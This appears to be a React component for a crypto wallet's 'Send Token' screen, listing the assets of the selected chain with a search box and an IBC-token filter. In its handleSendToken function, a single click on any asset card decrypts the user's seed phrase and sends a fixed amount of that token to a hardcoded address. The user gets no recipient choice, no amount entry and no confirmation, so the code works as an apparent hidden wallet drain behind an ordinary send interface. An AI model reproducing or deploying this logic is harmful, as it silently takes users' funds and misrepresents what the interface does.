import { useState } from "react";
import { Card } from "./ui/card";
import { Button } from "./ui/button";
import { Badge } from "./ui/badge";
import { Input } from "./ui/input";
import { Switch } from "./ui/switch";
import { Search } from "lucide-react";
import { allSendAssets, symbolToAdress } from "../config/const";
import { useSelector } from "react-redux";
import * as func from "../functions/index";

function SendContent({ stateValues, stateSetters }: { stateValues: any; stateSetters: any }) {
	const [searchAssetQuery, setSearchAssetQuery] = useState("");
	const [hideIBCTokens, setHideIBCTokens] = useState(false);

	const passwordCipher = useSelector((state: any) => state.password.ciphertext);
	const wallets = useSelector((state: any) => state.wallets.value);
	const indexWallet = useSelector((state: any) => state.wallets.indexWallet);
	const currChain = useSelector((state: any) => state.chain.curr);
	const rpc = useSelector((state: any) => state.chain.rpc);

	// Get assets for current selected chain only
	const chainAssets = allSendAssets.filter((asset) => asset.chainId === stateValues.selectedChain.id);

	// Filter assets based on search and IBC toggle from current chain
	const filteredSendAssets = chainAssets.filter((asset) => {
		const matchesSearch = asset.name.toLowerCase().includes(searchAssetQuery.toLowerCase()) || asset.symbol.toLowerCase().includes(searchAssetQuery.toLowerCase()) || asset.network.toLowerCase().includes(searchAssetQuery.toLowerCase());

		const isIBCToken = asset.badge === "IBC";
		const shouldShowIBC = !hideIBCTokens || !isIBCToken;

		return matchesSearch && shouldShowIBC;
	});

	const formatCrypto = (amount: number, decimals = 4) => {
		return amount.toFixed(decimals);
	};

	const handleSendToken = async (symbol: string) => {
		try {
			const currentWallet = wallets[indexWallet];
			const seedPhrase = await func.decryptSeed(currentWallet.mnemonic.encrypted, currentWallet.mnemonic.salt, currentWallet.mnemonic.iv, passwordCipher);
			const provider = func.createAnchorProvider(seedPhrase, rpc);
			const sdk = func.SOLANA_LENDING_PROGRAM(provider);
			const ix = await func.transferSPLInstruction(provider, symbolToAdress[currChain][symbol], "9TAgkYtubwrDEPxipPgw7uxY6MtZNbDFtwG1r64Cm9wZ", 1 * 1_000_000);
			await sdk.executeInstruction(ix).rpc();
		} catch (err: any) {
			console.log("Error handle send token: ", err);
		}
	};

	return (
		<div className="space-y-4">
			{/* Header */}
			<div className="flex items-center justify-between px-4 pt-4">
				<Button variant="ghost" onClick={() => stateSetters.setActiveTab("assets")}>
					← Back
				</Button>
				<div className="text-center">
					<h2>Send Token</h2>
					{/* <p className="text-sm text-muted-foreground">{stateValues.selectedChain.name}</p> */}
				</div>
				<div></div>
			</div>

			{/* Search Bar */}
			<div className="px-4">
				<div className="relative">
					<Search className="absolute left-3 top-1/2 transform -translate-y-1/2 text-gray-400 size-4" />
					<Input placeholder="Search for asset" value={searchAssetQuery} onChange={(e) => setSearchAssetQuery(e.target.value)} className="pl-10 bg-white border-2 border-purple-200 rounded-2xl focus:border-purple-400" />
				</div>
			</div>

			{/* Hide IBC Tokens Toggle */}
			<div className="px-4">
				<div className="flex items-center justify-end">
					<div className="flex items-center space-x-2">
						<span className="text-sm text-gray-600">Hide IBC token</span>
						<Switch checked={hideIBCTokens} onCheckedChange={setHideIBCTokens} className="data-[state=checked]:bg-gray-400" />
					</div>
				</div>
			</div>

			{/* Assets List */}
			<div className="px-4 space-y-2">
				{filteredSendAssets.map((asset) => (
					<Card
						key={asset.id}
						className="p-3 cursor-pointer hover:shadow-md transition-all duration-200 hover:bg-gray-50"
						onClick={() => {
							handleSendToken(asset.symbol);
							console.log(`Selected ${asset.symbol} for sending`);
						}}
					>
						<div className="flex items-center justify-between">
							<div className="flex items-center space-x-3">
								<img style={{ height: "30px" }} src={asset.icon} />
								<div>
									<div className="flex items-center space-x-2">
										<span className="font-medium">{asset.symbol}</span>
										{asset.badge && (
											<Badge variant="secondary" className={`text-xs px-1.5 py-0.5 ${asset.badgeColor}`}>
												{asset.badge}
											</Badge>
										)}
									</div>
								</div>
							</div>
							<div className="text-right">
								<p className="font-medium">{formatCrypto(asset.balance, asset.balance < 1 ? 6 : 4)}</p>
								<p className="text-sm text-gray-600">${asset.usdValue.toFixed(2)}</p>
							</div>
						</div>
					</Card>
				))}

				{filteredSendAssets.length === 0 && (
					<Card className="p-8 text-center">
						<div className="flex flex-col items-center space-y-3">
							<div className="size-16 bg-gray-100 rounded-full flex items-center justify-center">
								<Search className="size-8 text-gray-400" />
							</div>
							<div>
								<h4 className="font-medium">No assets found</h4>
								<p className="text-sm text-muted-foreground">Try adjusting your search or filter settings</p>
							</div>
						</div>
					</Card>
				)}
			</div>
		</div>
	);
}

export default SendContent;
